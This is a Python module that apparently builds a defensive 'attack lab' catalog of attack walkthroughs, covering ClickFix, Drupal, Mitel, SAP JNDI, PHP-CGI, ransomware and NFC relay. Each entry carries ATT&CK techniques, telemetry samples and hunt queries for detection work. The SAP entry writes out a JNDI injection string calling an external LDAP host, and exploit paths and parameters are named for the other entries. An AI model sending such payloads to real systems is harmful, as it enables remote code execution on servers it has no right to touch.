                        "why_missed": "Users grant permissions the fake bank asks for.",
                        "prime_sectors": ["banking_finance"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "edr", "line": "MTD: accessibility service enabled for com.banksecure.verify"}]},
             "hunt_hints": ["Accessibility services enabled for newly installed apps"]},
            {"stage": "c2_lateral", "techniques": _t("T1437.001", "Application Layer Protocol: Web Protocols", "T1641", "Data Manipulation"),
             "theory": {"how": "Card APDU exchanges are relayed through the operator's server to an accomplice's rooted phone, which "
                               "emulates the card at a terminal or ATM.",
                        "why_missed": "To the terminal it is a genuine card-present tap with the correct PIN.",
                        "prime_sectors": ["banking_finance", "retail"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "web", "line": "Relay server 203.0.113.19:5566 TLS, sessions bursty, 40-200 bytes per frame"}]},
             "hunt_hints": ["Mobile devices on the corporate network talking to raw IPs on uncommon ports"]},
            {"stage": "impact_exfil", "techniques": _t("T1657", "Financial Theft"),
             "theory": {"how": "Cash is withdrawn within minutes, often across borders, before the victim realises the card was relayed.",
                        "why_missed": "Correct PIN plus card-present: standard fraud rules approve it unless the location is checked "
                                      "against the cardholder's phone.",
                        "prime_sectors": ["banking_finance"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "web", "line": "Card 4471 contactless ATM withdrawal 400 EUR, terminal 900 km from the cardholder's last app login 6 min earlier"}]},
             "hunt_hints": ["Contactless ATM withdrawals far from the cardholder's recent mobile-app geolocation"]},
        ],
        "hunt_queries": [
            {"category": "proxy", "language": "spl", "title": "APK downloads from look-alike bank domains",
             "body": "{src:proxy} earliest=-7d uri_path=\"*.apk\" (url=\"*bank*\" AND (url=\"*verify*\" OR url=\"*secure*\"))\n| stats count values(url) BY src_ip http_user_agent"},
        ],
        "telemetry_categories": ["proxy", "mobile_mdm"],
    },
]

V1_BY_SLUG = {e["slug"]: e for e in V1_ENTRIES}

# Before -> after attacker state per stage for the converted v1 walkthroughs (Card 3).
V1_IMPACT = {
    "trojanized-dev-installer-sideloading": {
        "initial_access": ("Ad impression on a developer's search", "Signed installer plus a planted DLL on the laptop", ["Foothold on a developer machine"], "Developer endpoints hold source, secrets and CI access."),
        "execution_evasion": ("Files on disk", "Code running inside a trusted, signed process", ["Execution hidden behind a vendor signature"], "Endpoint protection trusts the process."),
        "persistence_privesc": ("Runs once", "Re-launches at every logon", ["Durable access"], "Clean-up needs the persisted pair removed."),
        "c2_lateral": ("Local access", "SSH keys, cloud and Git tokens", ["Keys to build systems and repositories"], "The compromise moves from a laptop to the software factory."),
        "impact_exfil": ("Developer tokens", "Source code theft or a poisoned release", ["Source code", "Release pipeline"], "A supply-chain incident affecting every customer."),
    },
    "partial-encryption-ransomware": {
        "initial_access": ("Bought credentials", "VPN session as a real employee", ["Valid remote access"], "The perimeter is passed with no exploit."),
        "execution_evasion": ("User session", "EDR blinded on many hosts", ["Freedom to run tools"], "Detection coverage silently drops."),
        "persistence_privesc": ("User account", "Domain administrator", ["Control of Active Directory"], "Every Windows system is now reachable."),
        "c2_lateral": ("Domain admin", "Copies of file shares in attacker cloud storage", ["Data for double extortion", "Encryptor staged everywhere"], "Leak-site extortion is now possible."),
        "impact_exfil": ("Staged encryptor", "Estate encrypted in minutes; backups deleted", ["Leverage for ransom"], "Full outage: patient care, production or trading stops."),
    },
    "nfc-relay-banking-trojan": {
        "initial_access": ("SMS recipient", "Fake bank app installed", ["App on the victim's phone"], "Bank customers are targeted outside any corporate control."),
        "execution_evasion": ("Installed app", "Card PIN captured and card tapped", ["PIN", "Live card session"], "The bank's own authentication is defeated."),
        "persistence_privesc": ("App running", "Hard-to-remove app with accessibility rights", ["Screen reading (OTPs)"], "Victims struggle to uninstall it."),
        "c2_lateral": ("Card session on phone", "Card relayed to an accomplice's device", ["Virtual cloned card"], "Card-present fraud from anywhere."),
        "impact_exfil": ("Relayed card", "Cash withdrawn at ATMs", ["Money"], "Direct financial loss and reimbursement claims."),
    },
}

REF_KEV = {"title": "CISA Known Exploited Vulnerabilities catalog", "url": "https://www.cisa.gov/known-exploited-vulnerabilities-catalog"}

CURATED_SPECS: list[dict] = [
    {"slug": "clickfix-stealc-asyncrat", "archetype": "phishing_clickfix", "v1": "clickfix-stealc-asyncrat",
     "title": "ClickFix fake CAPTCHA to Stealc and AsyncRAT",
     "summary": "A fake “verify you are human” page puts a command on the clipboard and talks the user into pasting it into Run. The user "
                "executes the loader themselves, so there is no attachment, exploit or download prompt.",
     "cves": [], "actors": [], "malware": ["Stealc", "AsyncRAT"], "severity": "high", "first_seen": "2024-03", "status": "Widespread in 2025–2026",
     "sectors": ["banking_finance", "healthcare", "technology_saas", "government", "retail", "energy_utilities"],
     "facts": {"malware": "AsyncRAT"},
     "references": [{"title": "MITRE ATT&CK T1204.004 Malicious Copy and Paste", "url": "https://attack.mitre.org/techniques/T1204/004/"},
                    {"title": "Proofpoint: From Clipboard to Compromise", "url": "https://www.proofpoint.com/us/blog/threat-insight/clipboard-compromise-powershell-self-pwn"}]},
    {"slug": "drupal-installer-takeover", "archetype": "web_app_rce",
     "title": "Drupal Core unauthenticated installer takeover",
     "summary": "On Drupal sites left in an unusual state, the core installer stays reachable. An unauthenticated visitor can re-run setup "
                "and take over the site, then run code as the web server (CISA KEV, added 27 Nov 2026).",
     "cves": ["CVE-2026-136716"], "actors": [], "malware": [], "severity": "critical", "first_seen": "2026-11", "status": "CISA KEV · actively exploited",
     "sectors": ["government", "retail", "energy_utilities"], "technologies": ["drupal", "php"],
     "facts": {"product": "Drupal Core", "host": "www.agency.example", "path": "/core/install.php", "exploit_param": "profile",
               "server_process": "php-fpm", "webroot": "/var/www/html", "cve": "CVE-2026-136716"},
     "overrides": {"stages": {"initial_access": {
         "concept": {"analogy": "A building whose front desk will hand anyone a master key if they say \"I'm the new owner\", because nobody switched the setup mode off.",
                     "points": ["Drupal's installer (/core/install.php) is meant to run once, before the site has an owner.",
                                "{cve}: on sites in certain unusual or exceptional states, the installer is still reachable on a live site.",
                                "An unauthenticated visitor re-runs setup, points the site at their own settings and becomes its administrator."],
                     "blind_spot": "Requests to install.php look like ordinary page views, and most WAFs allow them. Nothing about the request is malformed; the site simply should not be offering setup."},
         "visual": [{"kind": "browser", "url": "https://www.agency.example/core/install.php", "url_flag": "/core/install.php",
                     "url_why": "A live production site is offering its one-time setup page to anonymous visitors", "title": "Choose profile | Drupal",
                     "body": {"type": "page", "heading": "Choose profile", "lines": ["◉ Standard", "○ Minimal", "○ Demo: Umami Food Magazine"], "button": "Save and continue"}},
                    {"kind": "log", "source": "Web server access log",
                     "lines": ['198.51.100.61 - - [27/Nov/2026:03:14:07 +0000] "GET /core/install.php HTTP/1.1" 200 4120 "-" "python-requests/2.32"',
                               '198.51.100.61 - - [27/Nov/2026:03:14:09 +0000] "POST /core/install.php?profile=standard&langcode=en HTTP/1.1" 302 0 "-" "python-requests/2.32"'],
                     "flags": [{"target": "line:0", "match": '"GET /core/install.php HTTP/1.1" 200', "why": "A production site answering 200 to the installer is the vulnerable state"},
                               {"target": "line:1", "match": "POST /core/install.php", "why": "Someone is completing setup on a live site"}]}],
         "impact": {"before": "Unauthenticated internet visitor", "after": "Drupal administrator of {host}",
                    "gains": ["Site admin account", "Ability to upload modules (code execution)"],
                    "business": "The public website and its content are attacker-controlled; admin access leads to code execution through module upload."}}}},
     "references": [REF_KEV, {"title": "Drupal security advisories", "url": "https://www.drupal.org/security"}]},
    {"slug": "mitel-micollab-upload-rce", "archetype": "edge_device",
     "title": "Mitel MiCollab file upload to RCE chain",
     "summary": "Two MiCollab flaws in CISA KEV are chained: an unrestricted file upload (CVE-2026-133275) places a script on the portal, and "
                "OS command injection (CVE-2026-133323) runs commands on the appliance, which sits on both sides of the firewall.",
     "cves": ["CVE-2026-133275", "CVE-2026-133323"], "actors": [], "malware": [], "severity": "critical", "first_seen": "2026-11",
     "status": "CISA KEV · chained exploitation", "sectors": ["government", "healthcare", "banking_finance"], "technologies": ["mitel-micollab"],
     "facts": {"product": "Mitel MiCollab", "product_slug": "micollab", "host": "micollab.bank.example", "path": "/npm-admin/upload.action",
               "upload_path": "/npm-admin/upload.action", "cve": "CVE-2026-133275 / CVE-2026-133323"},
     "overrides": {"stages": {
         "initial_access": {"concept": {"points": ["MiCollab's web portal is exposed to the internet so remote staff can use voice and chat.",
                                                   "CVE-2026-133275 (unrestricted upload): a file feature accepts files it should refuse.",
                                                   "Edge appliances are prized because they sit on both sides of the firewall."]},
                            "impact": {"after": "A file of the attacker's choosing on the MiCollab portal"}},
         "execution_evasion": {"concept": {"points": ["CVE-2026-133323 (OS command injection): input reaches an operating-system command.",
                                                      "Together with the uploaded file, the attacker runs commands on the appliance.",
                                                      "The appliance's web service account becomes the attacker's shell."]}}}},
     "references": [REF_KEV, {"title": "Mitel security advisories", "url": "https://www.mitel.com/support/security-advisories"}]},
    {"slug": "sap-netweaver-jndi", "archetype": "web_app_rce", "unverified": True,
     "title": "SAP NetWeaver Portal JNDI injection",
     "summary": "A JNDI lookup injected into a NetWeaver Enterprise Portal parameter makes the Java server fetch and load an object from an "
                "attacker-controlled directory server, giving code execution as the SAP Java service. (Analyst-described; attach the "
                "SAP security note to verify versions and fixes.)",
     "cves": ["CVE-2025-42884"], "actors": [], "malware": [], "severity": "critical", "first_seen": "2025-11", "status": "Unverified · needs SAP note",
     "sectors": ["energy_utilities", "retail", "government", "banking_finance"], "technologies": ["sap-netweaver"],
     "facts": {"product": "SAP NetWeaver Enterprise Portal", "host": "portal.corp.example", "path": "/irj/portal", "exploit_param": "ldap_url",
               "server_process": "java (SAP J2EE server)", "webroot": "/usr/sap/SID/J00/j2ee", "cve": "CVE-2025-42884"},
     "overrides": {"stages": {"initial_access": {
         "techniques": [{"id": "T1190", "name": "Exploit Public-Facing Application"}, {"id": "T1203", "name": "Exploitation for Client Execution"}],
         "concept": {"analogy": "Like a receptionist who, when handed an address, drives there, picks up whatever box is waiting and opens it inside the office.",
                     "points": ["A portal parameter is passed to a Java naming (JNDI) lookup.", "The attacker supplies a lookup pointing at their own directory server.",
                                "The SAP Java server fetches and loads the object it receives, which runs the attacker's code."],
                     "blind_spot": "The request is a normal portal URL; the malicious part is a short string in a parameter, and the server makes the outbound LDAP call itself, which many egress rules allow."},
         "visual": [{"kind": "http_request", "method": "GET", "url": "https://portal.corp.example/irj/portal",
                     "headers": [["Host", "portal.corp.example"], ["User-Agent", "Mozilla/5.0"]], "body": "ldap_url=${jndi:ldap://203.0.113.77:1389/a}",
                     "flags": [{"target": "body", "match": "JNDI lookup redacted", "why": "A JNDI lookup in user input makes the server call out to the attacker"}]},
                    {"kind": "network", "flows": [{"src": "portal.corp.example", "dst": "203.0.113.77", "port": 1389, "proto": "LDAP", "malicious": True}]}],
         "impact": {"before": "Unauthenticated internet visitor", "after": "Code execution as the SAP J2EE service account",
                    "gains": ["Shell on the SAP application server", "Access to SAP secure storage"],
                    "business": "SAP runs finance, supply chain and HR; the attacker is inside the system of record."}}}},
     "references": [{"title": "SAP Security Patch Day", "url": "https://support.sap.com/en/my-support/knowledge-base/security-notes-news.html"}]},
    {"slug": "php2shell-runtime-rce", "archetype": "web_app_rce",
     "title": "PHP2Shell unauthenticated runtime RCE",
     "summary": "Crafted query strings reach the PHP runtime as command-line options on Windows PHP-CGI deployments, giving unauthenticated "
                "code execution as the web server account. Used to drop web shells and miners at scale.",
     "cves": ["CVE-2026-109618"], "actors": [], "malware": [], "severity": "critical", "first_seen": "2026-10", "status": "Mass exploitation (demo identifier)",
     "sectors": ["government", "retail", "technology_saas"], "technologies": ["php", "ms-windows"],
     "facts": {"product": "PHP-CGI on Windows", "host": "portal.agency.example", "path": "/cgi-bin/php-cgi.exe", "exploit_param": "%AD<runtime-option>",
               "server_process": "php-cgi.exe", "webroot": "C:\\inetpub\\wwwroot", "cve": "CVE-2026-109618"},
     "references": [{"title": "MITRE ATT&CK T1190 Exploit Public-Facing Application", "url": "https://attack.mitre.org/techniques/T1190/"}]},
    {"slug": "trojanized-dev-installer-sideloading", "archetype": "supply_chain", "v1": "trojanized-dev-installer-sideloading"},
    {"slug": "partial-encryption-ransomware", "archetype": "ransomware", "v1": "partial-encryption-ransomware"},
    {"slug": "nfc-relay-banking-trojan", "archetype": "mobile_nfc", "v1": "nfc-relay-banking-trojan"},
]

META_KEYS = ("title", "summary", "cves", "actors", "malware", "sectors", "severity", "first_seen", "status", "references")


def v1_cards(slug: str | None) -> list[dict]:
    """Legacy v1 stages with Card 3 (before / after) filled in, for the converter."""
    if not slug or slug not in V1_BY_SLUG:
        return []
    out = []
    for s in V1_BY_SLUG[slug]["stages"]:
        imp = V1_IMPACT.get(slug, {}).get(s["stage"])
        s2 = dict(s)
        if imp:
            s2.update(impact_before=imp[0], impact_after=imp[1], gains=imp[2], business=imp[3])
        out.append(s2)
    return out


def assemble(meta: dict, archetype: str, facts: dict, overrides: dict | None = None, v1_slug: str | None = None,
             origin: str = "curated") -> dict:
    from .attack_lab_archetypes import build
    from .attack_lab_sanitize import sanitize

    f = {"product": meta.get("title", ""), "host": "app.victim.example", "path": "/", "cve": ", ".join(meta.get("cves", [])) or "the flaw",
         "malware": ", ".join(meta.get("malware", [])) or "the implant", "exploit_param": "param", "server_process": "httpd",
         "webroot": "/var/www", "upload_path": "/upload", "product_slug": "app", **facts}
    body = build(archetype, f, overrides, v1_cards(v1_slug))
    entry = {**{k: meta.get(k) for k in META_KEYS}, "slug": meta["slug"], "origin": origin, "verified": not meta.get("unverified"),
             **body, "technologies": meta.get("technologies") or body["technologies"]}
    return sanitize(entry)


def _curated() -> list[dict]:
    out = []
    for spec in CURATED_SPECS:
        v1 = V1_BY_SLUG.get(spec.get("v1") or spec["slug"], {})
        meta = {**{k: v1.get(k) for k in META_KEYS if k in v1}, **{k: v for k, v in spec.items() if k in META_KEYS},
                "slug": spec["slug"], "unverified": spec.get("unverified"), "technologies": spec.get("technologies") or v1.get("technologies")}
        meta.setdefault("actors", v1.get("actors", []))
        meta.setdefault("malware", [])
        out.append(assemble(meta, spec["archetype"], spec.get("facts", {}), spec.get("overrides"), spec.get("v1")))
    return out


ENTRIES: list[dict] = _curated()
BY_SLUG = {e["slug"]: e for e in ENTRIES}


def summary(e: dict) -> dict:
    return {**{k: e.get(k) for k in ("slug", "title", "summary", "cves", "sectors", "severity", "first_seen", "status", "origin", "verified")},
            "techniques": sorted({t["id"] for s in e["stages"] for t in s["techniques"]}),
            "generation": {k: (e.get("generation") or {}).get(k) for k in ("mode", "state", "created_by", "created_at", "query")} if e.get("generation") else None}


def detail(e: dict) -> dict:
    return {**e, **summary(e), "stages": [{**s, "label": dict(STAGES)[s["stage"]]} for s in e["stages"]]}


def to_active_threat(e: dict) -> dict:
    """ActiveThreat fields for "Operationalize in Threat Radar" / "Hunt this stage"."""
    from .radar import LOG_CATEGORIES

    by = {s["stage"]: s for s in e["stages"]}
    init, impact = by["initial_access"], by["impact_exfil"]
    hints = [h for s in e["stages"] for h in s.get("hunt_hints", [])]
    tele = [{"id": f"RT-{i}", "category": c, "required": i == 1, "sourcetypes": [], "event_ids": [], "fields": [],
             "hunt_indicators": hints[:6] if i == 1 else [], "fallbacks": []}
            for i, c in enumerate(e.get("telemetry_categories", []), 1) if c in LOG_CATEGORIES]
    return {
        "id": f"AL-{e['slug']}"[:64], "title": e["title"], "cves": e.get("cves") or [], "severity": e.get("severity") or "high",
        "exploitation_status": ["active_exploit"], "affected_technologies": e.get("technologies") or [],
        "detail": {"affected_versions": [], "attacker_capability": (init["techniques"] or [{"name": "Initial access"}])[0]["name"],
                   "business_risk": impact["impact"].get("business", ""), "blast_radius_summary": e.get("summary", ""),
                   "attack_vectors": [f"{t['id']} {t['name']}" for t in init["techniques"]], "fix": "",
                   "target_sectors": e.get("sectors") or [], "actors": e.get("actors") or [], "required_telemetry": tele,
                   "queries": [{"id": f"Q{i}", **q} for i, q in enumerate(e.get("hunt_queries", []), 1)],
                   "prerequisites": [], "source": {"attack_lab": e["slug"]}},
    }
